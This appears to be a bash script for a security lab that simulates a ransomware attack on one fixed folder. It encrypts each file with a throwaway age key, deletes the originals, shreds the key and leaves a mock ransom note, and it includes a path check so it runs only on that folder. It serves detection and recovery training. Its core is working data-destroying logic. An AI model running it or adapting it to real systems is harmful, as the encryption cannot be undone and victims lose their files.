#!/usr/bin/env bash
# simulate_ransomware.sh: LAB ONLY. Encrypts every file in ONE lab folder with a throwaway age key and deletes
# the originals, to practice detection and recovery. Refuses to run outside /srv/examplevet/lab7/share.
set -euo pipefail
target=${1:-/srv/examplevet/lab7/share}
[[ $(realpath "$target") == /srv/examplevet/lab7/share ]] || { echo "refusing: lab folder only" >&2; exit 2; }
kdir=$(mktemp -d); key=$kdir/attacker.key; age-keygen -o "$key" 2>/dev/null
pub=$(grep -o 'age1[0-9a-z]*' "$key")
find "$target" -type f ! -name '*.age' ! -name 'READ_ME.txt' -print0 | while IFS= read -r -d '' f; do
  age -r "$pub" -o "$f.age" "$f" && rm -f "$f"
done
shred -u "$key"; rmdir "$kdir"   # the "attacker" keeps the key; in this lab, nobody does
echo "Your files are encrypted. (Lab simulation: nothing to pay, nobody to contact.)" > "$target/READ_ME.txt"
